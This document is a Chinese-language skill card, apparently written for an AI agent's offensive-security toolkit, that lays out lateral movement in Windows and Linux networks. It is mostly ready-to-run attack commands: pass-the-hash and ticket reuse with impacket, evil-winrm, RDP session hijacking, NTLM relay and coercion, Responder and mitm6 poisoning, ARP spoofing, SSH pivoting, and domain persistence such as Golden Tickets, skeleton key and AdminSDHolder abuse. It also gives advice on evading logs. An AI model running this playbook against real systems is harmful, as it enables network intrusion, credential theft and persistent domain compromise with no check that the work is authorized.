---
name: lateral-movement
aliases: ["有hash怎么打下一台", "pwn3d出来了下一步", "445通了口令不对", "票据能不能直接横向", "登录失败和拒绝访问咋分"]
description: >-
  手上有凭据（明文/hash/票据/私钥）要打下一台时用。触发：出现 `(Pwn3d!)`、SAM/NTDS 里脱出 hash、
  445 / 135 / 5985 / 3389 / 22 / 139 / 3306 开着、`STATUS_LOGON_FAILURE` 与 `STATUS_ACCESS_DENIED` 需要分清。
  优先 PtH / Overpass-the-Hash / Pass-the-Ticket 走认证面，爆破只作最后手段。
group: postexp
chain_stage: ⑪ 拿权后·横向
absorbed:
  - credential-lateral §3 横向执行（3.1–3.9）
  - 端口→协议矩阵
  - smb-lateral-movement / windows-lateral-movement / linux-lateral-movement
  - offensive-lateral-movement / database-lateral-pivot
version: 1.0.0
---

# 横向移动（凭据 → 下一台）

## 一、触发信号

- 手上已有凭据：明文口令、NTLM hash、ccache/kirbi 票据、SSH 私钥、数据库连接串。
- 端口面命中：`445` SMB、`135` RPC/WMI/DCOM、`5985/5986` WinRM、`3389` RDP、`22` SSH、`139` NetBIOS-SSN、`3306` MySQL。
- 返回码/文案：`STATUS_LOGON_FAILURE`（凭据错）、`STATUS_ACCESS_DENIED`（凭据对、权限不够）、`rpc_s_access_denied`、`NT_STATUS_ACCOUNT_LOCKED_OUT`、`KRB_AP_ERR_SKEW`（时钟偏差 >5min）、`KRB_AP_ERR_MODIFIED`（SPN 不匹配）、`WinRM::WSMV::CreatePipeline`（认证方式不匹配）。
- `nxc` 行尾 `(Pwn3d!)` = 该账号在目标上是本地管理员，这是入场券不是终点。

## 二、判据

| 级别 | 判定 | 门槛 |
|---|---|---|
| `lateral-confirmed` | 在目标上拿到**命令执行回显**（`whoami`/`hostname`）且身份与预期一致（`nt authority\system`、`DOM\user`） | 必须有回显；只有 `[+]` 不算拿下 |
| `lateral-unverified` | 认证成功（`[+]` 或 `Pwn3d!`），但命令无回显 | 进台账，不进报告 |
| `lateral-hint` | 端口开、协议探测有 banner、还没拿到可用凭据 | 记端口 + banner + 探测命令 |
| `false-positive` | 用自己新建的账号打进去（`self_created`）；或只看到端口开就写"已控制" | 只留过程，不计分 |

硬门槛：hash 类凭据**先判能不能直接过**再谈破解——NTLM 直接 PtH、Kerberos 票据直接 PttT，脱不出来不等于不能用。

## 三、命令（逐端口，先认证面后爆破）

### 3.1 通用三连（凭据有效性 + 签名 + 是否管理员）

```bash
nxc smb <TARGET> -u '<USER>' -p '<PASS>' -d '<DOM>'
nxc smb <TARGET> -u '<USER>' -H '<NTHASH>' -d '<DOM>' --continue-on-success
ntpdate -u <DC> 2>/dev/null; date -u        # 偏差 >5min 之后全 KRB_AP_ERR_SKEW
```

### 3.2 445 — SMB（主力，PtH 首选）

```bash
impacket-psexec  -hashes ':<NTHASH>' '<DOM>/<USER>@<TARGET>' 'cmd.exe /c whoami && hostname'   # 服务创建，最稳最响
impacket-wmiexec -hashes ':<NTHASH>' '<DOM>/<USER>@<TARGET>' 'whoami /priv'                    # 无服务落地
impacket-smbexec -hashes ':<NTHASH>' '<DOM>/<USER>@<TARGET>'                                   # 半交互
impacket-atexec  -hashes ':<NTHASH>' '<DOM>/<USER>@<TARGET>' 'whoami'                          # 计划任务
smbclient.py -hashes ':<NTHASH>' '<DOM>/<USER>@<TARGET>' -share C$ -c 'ls; put /tmp/t.exe t.exe'
```

判据：`nt authority\system` 或 `DOM\user` 回显；`Found writable share ADMIN$` + `Starting service` 是成功链路的必经行。
清理：`sc.exe stop PSEXESVC && sc.exe delete PSEXESVC && del C:\Windows\PSEXESVC.exe`。

### 3.3 135 — RPC / WMI / DCOM（无服务落地）

```bash
impacket-wmiexec  -hashes ':<NTHASH>' '<DOM>/<USER>@<TARGET>' 'ipconfig /all'
impacket-dcomexec -object MMC20 -hashes ':<NTHASH>' '<DOM>/<USER>@<TARGET>' 'cmd /c whoami'
rpcclient -U '<DOM>/<USER>%<PASS>' <TARGET> -c 'net localgroup administrators <USER> /add'
rpcclient -U '<DOM>/<USER>%<PASS>' <TARGET> -c 'setuserinfo2 <VICTIM> 23 <NEWPASS>'
```

判据：`Launching command shell` 后出回显；`rpcclient` 回 `result was NT_STATUS_OK`。
无回显但无报错 = 输出文件被 AV 拦（WMI 走 `ADMIN$\__<ts>` 回传），换 `-share` 重试。

### 3.4 5985 / 5986 — WinRM（自带文件上下行）

```bash
nxc winrm <TARGET> -u '<USER>' -p '<PASS>' -d '<DOM>' -x 'whoami /priv'
nxc winrm <TARGET> -u '<USER>' -H '<NTHASH>' -d '<DOM>' -x 'whoami /priv'
evil-winrm -i <TARGET> -u '<USER>' -H '<NTHASH>'                       # 会话内 upload / download 可搬文件
evil-winrm -i <TARGET> -u '<USER>' -p '<PASS>' -S -P 5986              # 5986 + TLS
```

判据：`Info: Establishing connection to remote endpoint` + PS 提示符；`nxc` 打 `(Pwn3d!)`。

### 3.5 3389 — RDP（PtH 走 Restricted Admin）

```bash
nxc smb <TARGET> -u '<USER>' -p '<PASS>' -M rdp -o ACTION=enable                # 若未开
xfreerdp /v:<TARGET> /u:<USER> /d:<DOM> /pth:<NTHASH> /restricted-admin /cert-ignore +auth-only
query user; qwinsta; tscon 3 /dest:rdp-tcp#2                                   # 会话接管（需 SYSTEM）
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow /t REG_DWORD /d 2 /f
mstsc /shadow:3 /v:<TARGET> /control                                          # 影子桌面，不动他密码
```

判据：`+auth-only` 退出码 0 = 凭据可过；`tscon` 无输出即成功（之后重连直接落进目标会话）。

### 3.6 22 — SSH（Linux 主战场）

```bash
sshpass -p '<PASS>' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null '<USER>'@<TARGET> 'id; hostname'
chmod 600 /tmp/id_rsa && ssh -i /tmp/id_rsa -o StrictHostKeyChecking=no '<USER>'@<TARGET> 'id'
ssh -o PreferredAuthentications=publickey -o BatchMode=yes -i /tmp/id_rsa '<USER>'@<TARGET> true && echo AUTH_OK
```

判据：`AUTH_OK` + `uid=` 回显。`Permission denied (publickey)` 是凭据问题，`Connection refused` 是服务/端口问题，两者分开记。

### 3.7 139 — NetBIOS-SSN（只开 139 的老段）

```bash
nxc smb <TARGET> -u '<USER>' -p '<PASS>' --port 139
smbclient -L //<TARGET>/ -p 139 -U '<DOM>/<USER>%<PASS>'
rpcclient -p 139 -U '<DOM>/<USER>%<PASS>' <TARGET> -c 'enumdomusers'
enum4linux-ng -A <TARGET> -u '<USER>' -p '<PASS>'
```

判据：`smbclient -L` 列共享 / `enumdomusers` 出用户列表。139 只跑过 SMB1 协商，很多现代命令失败是协议限制，不是权限不足。

### 3.8 3306 — MySQL（凭据直取，不爆破）

```bash
mysql -h <TARGET> -u '<USER>' -p'<PASS>' -e 'select user(),current_user(),version();'
mysql -h <TARGET> -u '<USER>' -p'<PASS>' -N -e "select table_schema,table_name,table_rows from information_schema.tables order by table_rows desc limit 20;"
mysql -h <TARGET> -u '<USER>' -p'<PASS>' -e "select @@secure_file_priv, @@version_compile_os;"
```

判据：`current_user()` 返回目标账号 + `information_schema` 有行 = 库权限成立；`secure_file_priv` 为空才谈 `INTO OUTFILE`。

### 3.9 认证面优先链（PtH → Overpass → PttT，爆破排最后）

```bash
# ① PtH：NTLM 直接过
impacket-psexec -hashes ':<NTHASH>' '<DOM>/<USER>@<TARGET>'
# ② Overpass-the-Hash：NTLM → TGT，之后全走 Kerberos（不再产生 NTLM 认证日志）
impacket-getTGT -hashes ':<NTHASH>' '<DOM>/<USER>' -dc-ip <DC>
export KRB5CCNAME=/tmp/<USER>.ccache
impacket-psexec -k -no-pass '<DOM>/<USER>@<TARGET>.<DOM>'
# ③ PttT：拿到的票据直接注入使用
export KRB5CCNAME=/tmp/<USER>.ccache; klist
impacket-wmiexec -k -no-pass '<DOM>/<USER>@<TARGET>.<DOM>' 'hostname'
# ④ 爆破：仅在前三条全不通，且已读锁定策略后
nxc smb <TARGET> --pass-pol -u '<USER>' -p '<PASS>'
```

判据：②③ 成功时 4624 的 `AuthenticationPackageName` 为 `Kerberos`（NTLM 面消失）；`klist` 能看到 `krbtgt/<DOM>@<DOM>`。

### 补充：1. Windows 远程执行矩阵（挑方式前先看留痕）

| 方式 | 端口 / 通道 | 主要留痕 | 手段 |
|---|---|---|---|
| SMB 服务执行 | 445 | 7045 服务创建、`PSEXESVC` | PsExec、`impacket-smbexec`、`sc.exe create` |
| WMI | 135 / 445 | WMI-Activity 日志、`ADMIN$\__<ts>` | `wmic /node: process call create`、`impacket-wmiexec` |
| WinRM | 5985 / 5986 | WSMan 日志、4103/4104 脚本块 | `Enter-PSSession`、`evil-winrm`、`nxc winrm` |
| DCOM | 135 | MMC 进程、DCOM 事件 | `impacket-dcomexec`（`MMC20.Application`） |
| 计划任务 | 任务服务 | 4698 | `schtasks /create /s <TARGET>`、`impacket-atexec` |
| RDP | 3389 | 4624 type 10 | `xfreerdp`（Restricted Admin）、会话劫持 `tscon` |
| 共享落地 | 445 | 文件读写信道（5140/5145） | `\\<TARGET>\C$` + 服务/任务拉起 |

三条先跑（不落任何工具）：

```bash
# 1) 探活 + 凭据有效性 + 能读哪些共享（一网段一把梭，比逐台试探省噪声）
nxc smb <CIDR>/24 -u '<USER>' -p '<PASS>' --shares --continue-on-success
# 2) 只有 hash 没有明文：PtH 远程执行
impacket-psexec -hashes :<NTHASH> <DOM>/<USER>@<TARGET>
# 3) 5985 开着就走 WinRM（比 psexec 安静，服务日志少）
evil-winrm -i <TARGET> -u '<USER>' -H <NTHASH>
```

命中后按表挑「噪声最低」的那一条执行；能用 WinRM 就不上 PsExec，能 wmiexec 就不 smbexec。

### 补充：2. 凭据复用（PTT / Overpass-the-Hash / pass-the-key）

```bash
# PTT：导出→注入票据（Rubeus 在 Windows 侧；Linux 侧直接用 ccache）
Rubeus.exe dump /nowrap            # 导出
Rubeus.exe ptt /ticket:<BASE64>    # 注入当前会话
export KRB5CCNAME=/tmp/<USER>.ccache; klist

# Overpass-the-Hash：NTLM hash → TGT（之后全走 Kerberos，NTLM 认证日志消失）
impacket-getTGT -hashes :<NTHASH> <DOM>/<USER> -dc-ip <DC>
export KRB5CCNAME=<USER>.ccache
impacket-psexec -k -no-pass <DOM>/<USER>@<TARGET>.<DOM>

# Pass-the-Key：有 AES256 key（Kerberoast 拿到的服务账号常见）时直接换 TGT
impacket-getTGT -aesKey <AES256> <DOM>/<USER> -dc-ip <DC>

# 顺序纪律：先 nxc smb 探活与权限，再挑噪声最低的执行方式
nxc smb <TARGET> -u '<USER>' -p '<PASS>' -d '<DOM>'
```

判据：`klist` 里有目标域 TGT 且 `-k -no-pass` 能执行命令；只有 `getTGT` 成功而执行失败，是 SPN/时钟问题，不是票据无效。

### 补充：3. Linux 与跳板

```bash
# SSH 密钥复用（找宿主上的私钥与 agent）
ls -la ~/.ssh; cat ~/.ssh/known_hosts | cut -d' ' -f1
ssh-add -l 2>/dev/null                          # 有 agent 直接借身份
chmod 600 <KEY>; ssh -i <KEY> <USER>@<TARGET> 'id'

# SSH 隧道/代理（打到下一个网段）
ssh -D 1080 -N -f <USER>@<JUMP>                 # socks5
ssh -L 8443:<INTERNAL_IP>:443 <USER>@<JUMP>     # 本地端口映射
ssh -R 9001:<INTERNAL_IP>:22 <USER>@<VPS>       # 反向（目标侧主动连出）

# Ansible / Salt 跳板滥用（控制端常存全量主机凭据）
cat /etc/ansible/hosts; ls /etc/salt/pki/master/ 2>/dev/null
ansible all -m shell -a 'id' --private-key=<KEY>

# 隧道选型：socks5 走 chisel/frp/ligolo-ng，多级级联走 Stowaway
```

判据：隧道要对端能通（`curl --socks5 127.0.0.1:1080 http://<INTERNAL>/`），只有本地端口 listen 成功不算。

### 补充：4. 检测点自检（别被打回）

横向动作会被下面这些日志钉住，执行前先想好怎么解释或怎么降噪：

| 日志 / 事件 | 对应动作 |
|---|---|
| 4624 type 3 / type 10 | 网络登录 / RDP 登录 |
| 4625 集中出现 | 口令喷洒 / 爆破 |
| 7045 | 服务创建（PsExec、`sc create`） |
| 4698 | 计划任务创建（`schtasks`、`atexec`） |
| WMI-Activity（5857/5860/5861） | `wmiexec` / WMI 订阅 |
| `PSEXESVC` 服务名 + `ADMIN$` 写入 | PsExec |
| 命令行含 `-enc` / base64 长串 | 编码载荷执行 |

自检三问：这条动作落在哪条日志上？目标有没有 EDR 会拦这个进程树？同一分钟里我打了几个账号（触发锁定/告警的阈值）？低慢小、限速、单发是纪律（细节在 `opsec` 侧）。

### 补充：offensive-lateral-movement 的可执行细节

**没有口令、只有 hash 时的三条升级路线（本卡 §3 之外的认证面）**

```bash
# ① Overpass-the-hash：用 hash 铸 TGT，再正常打 Kerberos
impacket-getTGT -hashes aad3b435b51404ee:<NT_HASH> corp.local/administrator
export KRB5CCNAME=administrator.ccache
impacket-psexec -k -no-pass corp.local/administrator@dc01.corp.local
# mimikatz 侧：sekurlsa::pth /user:administrator /domain:corp.local /ntlm:<NT_HASH> /run:powershell.exe
# ② 铸服务票（Silver）：只打某一台的文件共享/服务
impacket-getST -spn cifs/fileserver.corp.local -hashes aad3b435b51404ee:<NT_HASH> corp.local/administrator
# ③ 票据搬运：导出→注入→直接用
# sekurlsa::tickets /export → kerberos::ptt C:\tickets\admin_krbtgt.kirbi
```

**NTLM Relay（有主机在广播、且目标不强制 SMB 签名时最省事）**

```bash
nxc smb 10.10.10.0/24 --gen-relay-list relay_targets.txt     # 或 nmap --script smb2-security-mode -p 445
impacket-ntlmrelayx -tf relay_targets.txt -smb2support -c "whoami > C:\\relay_proof.txt"
impacket-ntlmrelayx -t ldaps://dc01.corp.local --shadow-credentials --shadow-target ws01$   # 打 LDAP 拿影子凭据
impacket-ntlmrelayx -t http://ca.corp.local/certsrv/certfnsh.asp -smb2support --adcs --template DomainController  # 打 ADCS 换证书
# 触发认证（coercion）：PetitPotam.py <LISTENER_IP> <DC_IP>｜dfscoerce.py｜printerbug.py
# 顺手铺 Responder 收 LLMNR/NBT-NS：responder -I eth0 -A（先分析模式）→ -wFb（再投毒）
```

**DCOM 两条 CLSID（不需要落二进制）**

```powershell
$com = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application","<TARGET>"))
$com.Document.ActiveView.ExecuteShellCommand("cmd.exe",$null,"/c whoami > C:\dcom_proof.txt","7")
$c2 = [activator]::CreateInstance([type]::GetTypeFromCLSID("9BA05972-F6A8-11CF-A442-00A0C90A8F39","<TARGET>"))
$c2.item().Document.Application.ShellExecute("cmd.exe","/c calc.exe","C:\Windows\System32",$null,0)
```

**RDP 会话接管在非 SYSTEM 上下文里怎么做**：把自己提升到 SYSTEM 再 `tscon`——`sc create sesshijack binpath= "cmd.exe /k tscon 2 /dest:console"` + `net start sesshijack`（`query user` 先看会话 ID）；用完 `sc delete`。

**域级持久面（拿到 DA 之后，不是横向本身但同一次落地）**：Golden `impacket-ticketer -nthash <KRBTGT> -domain-sid <SID> -domain corp.local administrator`；Silver `-spn cifs/<host>`；`misc::skeleton`（DC 上注入万能口令，重启失效）；AdminSDHolder `Add-DomainObjectAcl -TargetIdentity "CN=AdminSDHolder,CN=System,DC=corp,DC=local" -PrincipalIdentity <USER> -Rights All`（SDProp 60 分钟内传播）；DCShadow 双终端 `lsadump::dcshadow /object:… /push`；SID History `sid::add /sam:<USER> /new:S-1-5-21-…-512`。

**多跳（双 pivot）**：`ssh -L 2222:pivot2:22 user@pivot1` 再 `ssh -L 8445:10.10.30.50:445 -p 2222 user@127.0.0.1`；chisel 链在 pivot1 上起 `chisel server --port 9001 --reverse`，pivot2 用 `chisel client pivot1:9001 R:1081:socks` 再叠一层。

### 补充：offensive-netexec 的可执行细节

> 源卡 `hermes-skills/security/offensive-netexec/SKILL.md`（24641 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**LDAP Protocol**

```bash
nxc ldap <ip> -u user -p pass
nxc ldap <ip> -u user -p pass -k                        # Kerberos
nxc ldap <ip> -u user -p pass -k --kdcHost dc01.corp.local
```

**WinRM Protocol**

```bash
# Check auth
nxc winrm <ip> -u user -p pass

# Execute command
nxc winrm <ip> -u user -p pass -X whoami

# Credential dumping (admin required)
nxc winrm <ip> -u user -p pass --sam
nxc winrm <ip> -u user -p pass --lsa
nxc winrm <ip> -u user -p pass --dpapi   # no admin needed — dumps current user creds
```

**FTP Protocol**

```bash
# Auth check / spray
nxc ftp <ip> -u user -p pass
nxc ftp <ip> -u ~/users.txt -p ~/passwords.txt

# List files
nxc ftp <ip> -u user -p pass --ls

# Download / upload
nxc ftp <ip> -u user -p pass --get-file /remote/file.txt /local/file.txt
nxc ftp <ip> -u user -p pass --put-file /local/file.txt /remote/file.txt
```

### 补充：offensive-network-attacks 的可执行细节

> 源卡 `hermes-skills/security/offensive-network-attacks/SKILL.md`（20169 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**LLMNR / NBT-NS / mDNS Poisoning**

```bash
sudo responder -I eth0 -A                    # analyze mode -- observe without poisoning
sudo responder -I eth0 -wrf                  # full poisoning: -w WPAD, -r NBT-NS, -f fingerprint
# Hashes land in /opt/Responder/logs/
hashcat -m 5600 hashes.txt wordlist.txt -r rules/best64.rule   # NTLMv2
hashcat -m 5500 hashes.txt wordlist.txt                        # NTLMv1 (weaker)
```

**IPv6 Attacks**

```bash
sudo mitm6 -d corp.local -i eth0                                       # terminal 1: DNS takeover
impacket-ntlmrelayx -6 -t ldaps://dc01.corp.local \
  --delegate-access -wh attacker-wpad.corp.local                        # terminal 2: relay
```

**ARP Spoofing**

```bash
sudo bettercap -iface eth0
net.probe on                              # discover live hosts
net.show
set arp.spoof.targets 10.0.0.50          # single target
set arp.spoof.fullduplex true            # poison both victim and gateway
arp.spoof on
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 本地管理员（单机） | 脱本地凭据，找可复用的域账号 | `host-credential-harvest` |
| 域用户凭据 + 88/389 可达 | Kerberoast / AS-REP / ACL / ADCS | `ad-domain-dominance` |
| 多台同口令 / 同 hash | 批量验证，标出管理员登录面 | 本卡 §3.2 批量 `--continue-on-success` |
| 数据库凭据 | 从 DB 到 OS（UDF / xp_cmdshell / COPY PROGRAM） | `db-privesc` |
| 云 AK/SK | 枚举权限、横向到云控制面 | `cloud-iam-privesc` |
| 落地被查杀 / EDR 拦 | 换载荷与执行方式 | `av-edr-evasion` |
| 要长期驻留 | 持久化选型（用户层/服务/内核） | `windows-persistence`、`linux-persistence` |

## 五、常见假阴性（这几条会误判成打不进去）

1. **`STATUS_ACCESS_DENIED` 当成凭据错**：凭据是对的、权限不够；换有管理员权限的账号或先提权，别回去猜口令。
2. **PtH 失败就判"不支持"**：目标开 SMB 签名或强制 Kerberos 时 PtH 必失败，改走 Overpass-the-Hash（`getTGT` → `-k -no-pass`）。
3. **`KRB_AP_ERR_SKEW` 当成密码错**：时钟偏差 >5min；先对齐 DC 再重试，别连打十次把账号锁了。
4. **`evil-winrm` 认证失败就判 WinRM 没开**：`WinRM::WSMV::CreatePipeline` 多是认证方式问题（域账号要 `DOM\user` 或改 hash），先用 `nxc winrm` 判连通性。
5. **3389 上 PtH 失败就判 RDP 不可用**：很多环境 `DisableRestrictedAdmin=1`，改走会话劫持或 `tscon`。
6. **139 上跑 psexec 失败判"没权限"**：139 只跑 SMB1 协商，换 445 或 `rpcclient`。
7. **3306 用错源 IP 判"拒绝连接"**：MySQL 账号绑定 `user@host`，同一账号从不同源 IP 结果不同。
8. **`getTGT` 成功就当已经拿下**：TGT 只是票，`-k -no-pass` 执行失败多半是 SPN 写成 IP、或时钟偏差；用 FQDN 并在命令里带 `-dc-ip`。
9. **SSH 隧道 listen 成功就判"进内网了"**：必须用 `curl --socks5` / `nc` 从隧道真访问一个内网目标才算；本地监听是自证不是突破。
10. **只打 445 忽略 5985**：很多环境 445 被段间策略封死但 WinRM 放通；445 不通先试 5985/5986 再下结论。
11. **把 `--continue-on-success` 用在域管账号上**：撞上锁定阈值会一次锁掉一片主机；批量碰撞前先 `--pass-pol` 读锁定策略。

## 六、清理与留痕

- 落地必删：`PSEXESVC.exe` 与服务名、`ADMIN$\__*`、`C:\Windows\Temp\*.tmp`、`execute.bat`、`__output`。
- 开过的 RDP 策略复原：`fDenyTSConnections=1`、删 `Shadow` 键；`logoff <ID>` 前先确认不是真实用户在用。
- 加过的账号 / 改过的密码 / 改过的组必须回滚，并在清场表逐条记（谁、哪台、何时、恢复命令）。
- 每条横向留四列：**源主机 → 目标主机 + 凭据（打码）+ 命令原文 + 回显摘要**；报告靠这四列复现。
- 时间线对齐：横向动作 UTC 必须能对上目标 4624/4625，否则交付时会被质疑"不是从这台打的"。

## 七、与相邻卡分工

`lateral-movement` 只管"用已有凭据打下一台并留痕"；凭据从哪来归 `host-credential-harvest`，落到域里怎么到域管归 `ad-domain-dominance`。

---

## 脚本清单

本卡自带 2 个脚本（`scripts/` 目录），全部可 `-h` / `--help` 查看参数。

| 文件 | 用途 |
|---|---|
| `psexec_lateral.py` | lateral-movement: psexec lateral.py |
| `wmi_lateral.py` | lateral-movement: wmi lateral.py |

```bash
cd /root/.hermes/skills/security/lateral-movement/scripts
for f in *.py *.sh; do [ -e "$f" ] || continue; echo "=== $f"; head -3 "$f" | sed -n "/^#/p" | head -2; done
```
